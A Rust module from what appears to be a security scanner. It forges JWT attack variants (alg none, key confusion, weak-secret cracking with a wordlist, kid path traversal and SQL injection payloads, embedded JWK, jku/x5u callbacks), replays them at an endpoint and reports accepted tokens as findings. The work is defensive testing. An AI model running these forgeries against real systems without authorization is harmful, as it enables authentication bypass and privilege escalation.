//! JWT attacks: forge variants of a token that a server with broken verification would accept
//! (`alg: none`, stripped signature, HMAC/public-key confusion, cracked weak secret, `kid`
//! injection, embedded JWK, `jku`/`x5u` pointing at a callback URL), then replay each in place of
//! the original token and compare against the valid token and a tampered-signature control.

use std::sync::LazyLock;

use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD as B64;
use policy::{ActionRisk, PolicyDecision};
use ring::rand::SystemRandom;
use ring::signature::{ECDSA_P256_SHA256_FIXED_SIGNING, EcdsaKeyPair, KeyPair};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256, Sha384, Sha512};

use crate::active::{AuditRequest, Probe, Scan, canary};
use crate::api_audit::ApiAuditSeverity;
use crate::api_scan::{EndpointFinding, persist_endpoint_finding};
use crate::intruder::{AttackContext, AttackControl};
use crate::login::Slot;

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtForgeOptions {
    /// PEM public key of an RS/ES/PS-signed token, for HMAC key confusion.
    #[serde(default)]
    pub public_key_pem: Option<String>,
    /// Secrets tried after the built-in weak-secret list.
    #[serde(default)]
    pub secret_wordlist: Vec<String>,
    /// Claims merged into every forged payload (e.g. `{"role":"admin"}`).
    #[serde(default)]
    pub claim_overrides: Map<String, Value>,
    /// Callback URL used for `jku` and `x5u` headers: a fetch shows the server follows them.
    #[serde(default)]
    pub callback_url: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtVariant {
    pub id: String,
    pub description: String,
    pub token: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtForgeResult {
    pub variants: Vec<JwtVariant>,
    /// HMAC secret that verifies the original token, when one was found.
    pub cracked_secret: Option<String>,
    /// JWKS with the generated EC public key, to host at a `jku` URL you control.
    pub jwks_json: String,
}

/// Weak HMAC secrets seen in tutorials, defaults and leaked configs (Penta-authored list).
const WEAK_SECRETS: &[&str] = &[
    "",
    "secret",
    "Secret",
    "SECRET",
    "secret123",
    "secretkey",
    "secret_key",
    "secret-key",
    "SECRET_KEY",
    "mysecret",
    "my_secret",
    "my-secret",
    "my-secret-key",
    "mysecretkey",
    "supersecret",
    "super-secret",
    "topsecret",
    "s3cr3t",
    "your-256-bit-secret",
    "your-384-bit-secret",
    "your-512-bit-secret",
    "your_jwt_secret",
    "your-secret-key",
    "yoursecretkey",
    "jwt",
    "jwtsecret",
    "jwt_secret",
    "jwt-secret",
    "JWT_SECRET",
    "jwtkey",
    "jwt-key",
    "key",
    "privatekey",
    "private",
    "password",
    "Password",
    "password123",
    "pass",
    "123456",
    "12345678",
    "1234567890",
    "qwerty",
    "letmein",
    "changeme",
    "change-me",
    "changeit",
    "default",
    "admin",
    "test",
    "testing",
    "dev",
    "development",
    "production",
    "token",
    "auth",
    "authsecret",
    "hello",
    "example",
    "keyboard cat",
    "shhhhh",
    "shhhhhhared-secret",
    "gZH75aKtMN3Yj0iPS4hcgUuTwjAzZr9C",
    "app_secret",
    "appsecret",
    "api_secret",
    "apisecret",
    "session_secret",
    "node",
    "express",
    "django-insecure",
    "laravel",
    "rails",
    "flask",
    "spring",
];

/// Shared EC key for embedded-JWK and `jku` variants; one per process.
static FORGE_KEY: LazyLock<Option<(EcdsaKeyPair, SystemRandom)>> = LazyLock::new(|| {
    let rng = SystemRandom::new();
    let pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_FIXED_SIGNING, &rng).ok()?;
    let key =
        EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_FIXED_SIGNING, pkcs8.as_ref(), &rng).ok()?;
    Some((key, rng))
});

/// Names [`FORGE_KEY`] in the tokens and in the key set to host for them.
static FORGE_KID: LazyLock<String> = LazyLock::new(|| canary("kid"));

fn hmac<D: Digest>(block: usize, key: &[u8], msg: &[u8]) -> Vec<u8> {
    let mut k = if key.len() > block {
        D::digest(key).to_vec()
    } else {
        key.to_vec()
    };
    k.resize(block, 0);
    let mut inner = D::new();
    inner.update(k.iter().map(|b| b ^ 0x36).collect::<Vec<u8>>());
    inner.update(msg);
    let mut outer = D::new();
    outer.update(k.iter().map(|b| b ^ 0x5c).collect::<Vec<u8>>());
    outer.update(inner.finalize());
    outer.finalize().to_vec()
}

fn hmac_for(alg: &str, key: &[u8], msg: &[u8]) -> Option<Vec<u8>> {
    match alg {
        "HS256" => Some(hmac::<Sha256>(64, key, msg)),
        "HS384" => Some(hmac::<Sha384>(128, key, msg)),
        "HS512" => Some(hmac::<Sha512>(128, key, msg)),
        _ => None,
    }
}

struct Parsed {
    header: Map<String, Value>,
    payload: Map<String, Value>,
    signing_input: String,
    signature: Vec<u8>,
}

fn parse(token: &str) -> Result<Parsed, String> {
    let token = token.trim();
    let token = token
        .strip_prefix("Bearer ")
        .or_else(|| token.strip_prefix("bearer "))
        .unwrap_or(token);
    let mut parts = token.split('.');
    let (Some(h), Some(p), Some(s), None) =
        (parts.next(), parts.next(), parts.next(), parts.next())
    else {
        return Err("A JWS token has three dot-separated parts".into());
    };
    let decode_obj = |part: &str, what: &str| -> Result<Map<String, Value>, String> {
        let bytes = B64
            .decode(part.trim_end_matches('='))
            .map_err(|e| format!("Invalid {what} base64url: {e}"))?;
        match serde_json::from_slice(&bytes) {
            Ok(Value::Object(obj)) => Ok(obj),
            _ => Err(format!("The {what} is not a JSON object")),
        }
    };
    Ok(Parsed {
        header: decode_obj(h, "header")?,
        payload: decode_obj(p, "payload")?,
        signing_input: format!("{h}.{p}"),
        signature: B64.decode(s.trim_end_matches('=')).unwrap_or_default(),
    })
}

fn encode_part(obj: &Map<String, Value>) -> String {
    B64.encode(Value::Object(obj.clone()).to_string())
}

/// Find the HMAC secret that verifies `token` among the built-in list and `extra`.
pub fn crack_hmac_secret(token: &str, extra: &[String]) -> Result<Option<String>, String> {
    let parsed = parse(token)?;
    let alg = parsed
        .header
        .get("alg")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    if !alg.starts_with("HS") || parsed.signature.is_empty() {
        return Ok(None);
    }
    let input = parsed.signing_input.as_bytes();
    Ok(WEAK_SECRETS
        .iter()
        .copied()
        .chain(extra.iter().map(|s| s.trim_end_matches(['\r', '\n'])))
        .find(|secret| {
            hmac_for(&alg, secret.as_bytes(), input).as_deref() == Some(&parsed.signature[..])
        })
        .map(str::to_string))
}

/// Build every applicable forged variant of `token`.
pub fn forge_jwt_variants(token: &str, opts: &JwtForgeOptions) -> Result<JwtForgeResult, String> {
    let parsed = parse(token)?;
    let alg = parsed
        .header
        .get("alg")
        .and_then(Value::as_str)
        .unwrap_or("HS256")
        .to_string();
    let mut payload = parsed.payload.clone();
    for (k, v) in &opts.claim_overrides {
        payload.insert(k.clone(), v.clone());
    }
    let body = encode_part(&payload);
    let mut variants = Vec::new();
    let mut push = |id: &str,
                    description: String,
                    header: &Map<String, Value>,
                    sign: &dyn Fn(&[u8]) -> Vec<u8>| {
        let input = format!("{}.{body}", encode_part(header));
        let sig = sign(input.as_bytes());
        variants.push(JwtVariant {
            id: id.to_string(),
            description,
            token: format!("{input}.{}", B64.encode(sig)),
        });
    };
    let with = |pairs: &[(&str, Value)]| {
        let mut h = parsed.header.clone();
        for (k, v) in pairs {
            h.insert((*k).to_string(), v.clone());
        }
        h
    };
    let unsigned = |_: &[u8]| Vec::new();

    for none in ["none", "None", "NONE", "nOnE"] {
        push(
            &format!("alg-none-{none}"),
            format!("Header alg \"{none}\" with no signature."),
            &with(&[("alg", json!(none))]),
            &unsigned,
        );
    }
    push(
        "signature-stripped",
        format!("Original alg {alg} with the signature removed."),
        &parsed.header,
        &unsigned,
    );
    let original_sig = parsed.signature.clone();
    // Without claim changes this is the original token itself.
    if !opts.claim_overrides.is_empty() {
        push(
        "original-signature",
        "The original signature over the (possibly modified) claims; accepted means the server does not check that the signature matches.".into(),
        &parsed.header,
        &|_| original_sig.clone(),
    );
    }
    if let Some(pem) = opts
        .public_key_pem
        .as_deref()
        .filter(|p| !p.trim().is_empty())
    {
        let trimmed = pem.trim().to_string();
        let with_newline = format!("{trimmed}\n");
        for (suffix, key) in [("", trimmed), ("-newline", with_newline)] {
            push(
                &format!("key-confusion{suffix}"),
                "HS256 signed with the server's public key as the HMAC secret (RS/ES to HS confusion).".into(),
                &with(&[("alg", json!("HS256"))]),
                &|input| hmac::<Sha256>(64, key.as_bytes(), input),
            );
        }
    }
    let cracked = crack_hmac_secret(token, &opts.secret_wordlist)?;
    if let Some(secret) = cracked.clone() {
        push(
            "weak-secret-resigned",
            format!("Re-signed with the cracked HMAC secret \"{secret}\"."),
            &parsed.header,
            &|input| hmac_for(&alg, secret.as_bytes(), input).unwrap_or_default(),
        );
    }
    push(
        "kid-path-traversal",
        "kid points at /dev/null (an empty file) and the token is HS256-signed with an empty key."
            .into(),
        &with(&[
            ("alg", json!("HS256")),
            ("kid", json!("../../../../../../../../dev/null")),
        ]),
        &|input| hmac::<Sha256>(64, b"", input),
    );
    push(
        "kid-sql-injection",
        "kid makes a key lookup query return 'x'; the token is HS256-signed with 'x'.".into(),
        &with(&[
            ("alg", json!("HS256")),
            ("kid", json!("x' UNION SELECT 'x'-- -")),
        ]),
        &|input| hmac::<Sha256>(64, b"x", input),
    );
    let mut jwks_json = String::new();
    if let Some((key, rng)) = FORGE_KEY.as_ref() {
        let point = key.public_key().as_ref();
        let jwk = json!({
            "kty": "EC",
            "crv": "P-256",
            "x": B64.encode(&point[1..33]),
            "y": B64.encode(&point[33..65]),
            "kid": *FORGE_KID,
            "use": "sig",
            "alg": "ES256",
        });
        jwks_json = json!({ "keys": [jwk.clone()] }).to_string();
        let es256 = |input: &[u8]| {
            key.sign(rng, input)
                .map(|s| s.as_ref().to_vec())
                .unwrap_or_default()
        };
        push(
            "embedded-jwk",
            "ES256 signed with a fresh key whose public half is embedded in the header (jwk)."
                .into(),
            &with(&[
                ("alg", json!("ES256")),
                ("kid", json!(*FORGE_KID)),
                ("jwk", jwk),
            ]),
            &es256,
        );
        if let Some(url) = opts
            .callback_url
            .as_deref()
            .filter(|u| !u.trim().is_empty())
        {
            let url = url.trim();
            push(
                "jku-callback",
                format!(
                    "ES256 with jku = {url}: a request there means the server fetches keys from token-supplied URLs."
                ),
                &with(&[
                    ("alg", json!("ES256")),
                    ("kid", json!(*FORGE_KID)),
                    ("jku", json!(url)),
                ]),
                &es256,
            );
            push(
                "x5u-callback",
                format!(
                    "ES256 with x5u = {url}: a request there means the server fetches certificates from token-supplied URLs."
                ),
                &with(&[
                    ("alg", json!("ES256")),
                    ("kid", json!(*FORGE_KID)),
                    ("x5u", json!(url)),
                ]),
                &es256,
            );
        }
    }
    Ok(JwtForgeResult {
        variants,
        cracked_secret: cracked,
        jwks_json,
    })
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtProbeSummary {
    pub status: u16,
    pub length: usize,
    pub traffic_id: i64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtAttackResult {
    pub id: String,
    pub description: String,
    pub token: String,
    pub response: Option<JwtProbeSummary>,
    /// Answered like the valid token and unlike the tampered-signature control.
    pub accepted: bool,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct JwtAttackReport {
    pub baseline: Option<JwtProbeSummary>,
    pub control: Option<JwtProbeSummary>,
    /// The valid token and a tampered signature get the same answer, so acceptance cannot be
    /// told apart (the endpoint may not check the token at all).
    pub inconclusive: bool,
    pub results: Vec<JwtAttackResult>,
    pub findings: Vec<EndpointFinding>,
    pub error: Option<String>,
}

fn summary(p: &Probe) -> JwtProbeSummary {
    JwtProbeSummary {
        status: p.status,
        length: p.body.len(),
        traffic_id: p.traffic_id,
    }
}

fn alike(a: &Probe, b: &Probe) -> bool {
    a.status == b.status && a.body.len().abs_diff(b.body.len()) <= 32.max(a.body.len() / 20)
}

fn replace_token(req: &AuditRequest, from: &str, to: &str) -> AuditRequest {
    AuditRequest {
        method: req.method.clone(),
        url: req.url.replace(from, to),
        headers: req
            .headers
            .iter()
            .map(|(k, v)| (k, v.replace(from, to)))
            .collect(),
        body: replace_bytes(&req.body, from.as_bytes(), to.as_bytes()),
    }
}

/// `body` with every `from`, which is not empty, replaced by `to`.
fn replace_bytes(body: &[u8], from: &[u8], to: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(body.len());
    let mut at = 0;
    while let Some(found) = crate::xml::find(body, at, from) {
        out.extend_from_slice(&body[at..found]);
        out.extend_from_slice(to);
        at = found + from.len();
    }
    out.extend_from_slice(&body[at..]);
    out
}

/// The headers and cookies that carry `token`: what a session must not fill while forgeries
/// of it are under test.
fn token_slots(req: &AuditRequest, token: &str) -> Vec<Slot> {
    let mut slots = Vec::new();
    for (name, value) in req.headers.iter().filter(|(_, v)| v.contains(token)) {
        if !name.eq_ignore_ascii_case("cookie") {
            slots.push(Slot::Header(name.to_string()));
            continue;
        }
        slots.extend(
            value
                .split(';')
                .filter(|pair| pair.contains(token))
                .filter_map(|pair| pair.split_once('='))
                .map(|(cookie, _)| Slot::Cookie(cookie.trim().to_string())),
        );
    }
    slots
}

/// Tampered copy of `token`: first signature character changed. The last one may hold only
/// padding bits, which lenient decoders ignore, so changing it can leave the signature valid.
fn tampered(token: &str) -> String {
    let (signed, signature) = token.rsplit_once('.').unwrap_or(("", token));
    let mut rest = signature.chars();
    let first = match rest.next() {
        Some('A') => "B",
        // An unsigned token gets a signature.
        Some(_) | None => "A",
    };
    format!("{signed}.{first}{}", rest.as_str())
}

/// Send `request` with `token` replaced by each variant. Accepted variants become findings.
pub async fn run_jwt_attack(
    request: &AuditRequest,
    token: &str,
    variants: &[JwtVariant],
    ctx: AttackContext<'_>,
    control: &AttackControl,
) -> JwtAttackReport {
    let _work = policy::stop::begin(policy::stop::WorkKind::Scan);
    let mut report = JwtAttackReport::default();
    if let PolicyDecision::Deny { reason } | PolicyDecision::RequireApproval { reason } = ctx
        .policy
        .evaluate_action_risk(ActionRisk::Active, "jwt_attack")
    {
        report.error = Some(reason);
        return report;
    }
    let token = token.trim();
    let in_request = request.url.contains(token)
        || crate::xml::find(&request.body, 0, token.as_bytes()).is_some()
        || request.headers.iter().any(|(_, v)| v.contains(token));
    if token.is_empty() || !in_request {
        report.error = Some("The token does not occur in the request".into());
        return report;
    }
    let mut scan = Scan::new(ctx, control, variants.len() + 2);
    let tested = token_slots(request, token);
    let (Some(base), Some(ctrl)) = (
        scan.send_testing(request, tested.clone()).await,
        scan.send_testing(
            &replace_token(request, token, &tampered(token)),
            tested.clone(),
        )
        .await,
    ) else {
        report.error = Some(scan.no_baseline());
        return report;
    };
    report.inconclusive = alike(&base, &ctrl);
    report.baseline = Some(summary(&base));
    report.control = Some(summary(&ctrl));
    for variant in variants {
        if control.is_stopped() {
            break;
        }
        let probe = scan
            .send_testing(
                &replace_token(request, token, &variant.token),
                tested.clone(),
            )
            .await;
        if let Some(why) = &scan.signed_out {
            report.error = Some(why.clone());
            break;
        }
        if scan.halted.is_some() {
            break;
        }
        let accepted = !report.inconclusive
            && probe
                .as_ref()
                .is_some_and(|p| p.status == base.status && !alike(p, &ctrl));
        if accepted && let Some(p) = &probe {
            let mut finding = EndpointFinding {
                rule_id: format!("jwt-{}", variant.id),
                category: "Broken authentication (JWT)".into(),
                cwe: "CWE-347".into(),
                severity: if variant.id == "jku-callback" || variant.id == "x5u-callback" {
                    ApiAuditSeverity::High
                } else {
                    ApiAuditSeverity::Critical
                },
                confidence: None,
                title: format!("JWT accepted with forged token: {}", variant.id),
                evidence: format!(
                    "{}\nValid token: {} ({} bytes); tampered signature: {} ({} bytes); forged: {} ({} bytes).",
                    variant.description,
                    base.status,
                    base.body.len(),
                    ctrl.status,
                    ctrl.body.len(),
                    p.status,
                    p.body.len()
                ),
                remediation: "Verify every token with a fixed algorithm and a server-side key; reject alg none, embedded or remote keys (jwk, jku, x5u), and untrusted kid values; use a long random HMAC secret.".into(),
                method: request.method.clone(),
                url: request.url.clone(),
                traffic_id: Some(p.traffic_id),
                finding_id: None,
            };
            finding.finding_id = persist_endpoint_finding(ctx, &finding, "jwt");
            report.findings.push(finding);
        }
        report.results.push(JwtAttackResult {
            id: variant.id.clone(),
            description: variant.description.clone(),
            token: variant.token.clone(),
            response: probe.as_ref().map(summary),
            accepted,
        });
    }
    report.error = scan.dead_failure();
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hs256(secret: &str, header: &Value, payload: &Value) -> String {
        let input = format!(
            "{}.{}",
            B64.encode(header.to_string()),
            B64.encode(payload.to_string())
        );
        let sig = hmac::<Sha256>(64, secret.as_bytes(), input.as_bytes());
        format!("{input}.{}", B64.encode(sig))
    }

    /// `…A` and `…B` decode to the same 32-byte signature, so the change must not be there.
    #[test]
    fn a_tampered_signature_decodes_to_other_bytes() -> Result<(), String> {
        use base64::engine::{GeneralPurpose, GeneralPurposeConfig};
        let lenient = GeneralPurpose::new(
            &base64::alphabet::URL_SAFE,
            GeneralPurposeConfig::new()
                .with_decode_allow_trailing_bits(true)
                .with_decode_padding_mode(base64::engine::DecodePaddingMode::Indifferent),
        );
        let bytes = |token: &str| {
            let (_, sig) = token.rsplit_once('.').ok_or("no signature")?;
            lenient.decode(sig).map_err(|e| e.to_string())
        };
        for sig in [[0_u8; 32], [0xff; 32]] {
            let token = format!("aa.bb.{}", B64.encode(sig));
            let other = tampered(&token);
            assert!(other.starts_with("aa.bb."), "{other}");
            assert_eq!(other.len(), token.len());
            assert_ne!(bytes(&other)?, bytes(&token)?, "{other}");
        }
        assert_eq!(tampered("aa.bb."), "aa.bb.A");
        Ok(())
    }

    #[test]
    fn hmac_matches_rfc4231_case_2() {
        let mac = hmac::<Sha256>(64, b"Jefe", b"what do ya want for nothing?");
        assert_eq!(
            hex::encode(mac),
            "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843"
        );
        let mac = hmac::<Sha512>(128, b"Jefe", b"what do ya want for nothing?");
        assert!(hex::encode(mac).starts_with("164b7a7bfcf819e2e395fbe73b56e0a387bd64222e831fd6"));
    }

    #[test]
    fn weak_secrets_are_cracked_and_variants_are_well_formed() -> Result<(), String> {
        let token = hs256(
            "your-256-bit-secret",
            &json!({"alg":"HS256","typ":"JWT"}),
            &json!({"sub":"alice","role":"user"}),
        );
        assert_eq!(
            crack_hmac_secret(&token, &[])?.as_deref(),
            Some("your-256-bit-secret")
        );
        let strong = hs256("x9!Qz-long-random", &json!({"alg":"HS256"}), &json!({}));
        assert_eq!(
            crack_hmac_secret(&strong, &["x9!Qz-long-random\r\n".into()])?.as_deref(),
            Some("x9!Qz-long-random")
        );

        let opts = JwtForgeOptions {
            claim_overrides: [("role".to_string(), json!("admin"))].into_iter().collect(),
            callback_url: Some("http://cb.test/x".into()),
            ..JwtForgeOptions::default()
        };
        let forged = forge_jwt_variants(&token, &opts)?;
        assert_eq!(
            forged.cracked_secret.as_deref(),
            Some("your-256-bit-secret")
        );
        let ids: Vec<&str> = forged.variants.iter().map(|v| v.id.as_str()).collect();
        for want in [
            "alg-none-none",
            "alg-none-nOnE",
            "signature-stripped",
            "weak-secret-resigned",
            "kid-path-traversal",
            "kid-sql-injection",
            "embedded-jwk",
            "jku-callback",
            "x5u-callback",
        ] {
            assert!(ids.contains(&want), "{want} missing from {ids:?}");
        }
        let resigned = forged
            .variants
            .iter()
            .find(|v| v.id == "weak-secret-resigned")
            .ok_or("missing")?;
        assert_eq!(
            crack_hmac_secret(&resigned.token, &[])?.as_deref(),
            Some("your-256-bit-secret")
        );
        assert_eq!(
            parse(&resigned.token)?.payload.get("role"),
            Some(&json!("admin"))
        );
        let none = forged
            .variants
            .iter()
            .find(|v| v.id == "alg-none-none")
            .ok_or("missing")?;
        assert!(none.token.ends_with('.'));

        // The embedded-JWK signature verifies with the embedded key.
        let jwk_variant = forged
            .variants
            .iter()
            .find(|v| v.id == "embedded-jwk")
            .ok_or("missing")?;
        let p = parse(&jwk_variant.token)?;
        let jwk = p.header.get("jwk").ok_or("no jwk")?;
        let coord = |k: &str| {
            B64.decode(jwk[k].as_str().unwrap_or_default())
                .unwrap_or_default()
        };
        let mut point = vec![4_u8];
        point.extend(coord("x"));
        point.extend(coord("y"));
        ring::signature::UnparsedPublicKey::new(&ring::signature::ECDSA_P256_SHA256_FIXED, point)
            .verify(p.signing_input.as_bytes(), &p.signature)
            .map_err(|_| "embedded-jwk signature does not verify")?;
        assert!(forged.jwks_json.contains("\"P-256\""));
        Ok(())
    }

    #[test]
    fn key_confusion_needs_a_public_key() -> Result<(), String> {
        let token = hs256(
            "k-long-unguessable-0001",
            &json!({"alg":"RS256"}),
            &json!({"sub":"a"}),
        );
        let none = forge_jwt_variants(&token, &JwtForgeOptions::default())?;
        assert!(
            !none
                .variants
                .iter()
                .any(|v| v.id.starts_with("key-confusion"))
        );
        let pem = "-----BEGIN PUBLIC KEY-----\nMFkw\n-----END PUBLIC KEY-----\n";
        let with = forge_jwt_variants(
            &token,
            &JwtForgeOptions {
                public_key_pem: Some(pem.into()),
                ..JwtForgeOptions::default()
            },
        )?;
        let v = with
            .variants
            .iter()
            .find(|v| v.id == "key-confusion")
            .ok_or("missing")?;
        let p = parse(&v.token)?;
        assert_eq!(p.header.get("alg"), Some(&json!("HS256")));
        assert_eq!(
            hmac::<Sha256>(64, pem.trim().as_bytes(), p.signing_input.as_bytes()),
            p.signature
        );
        Ok(())
    }
}
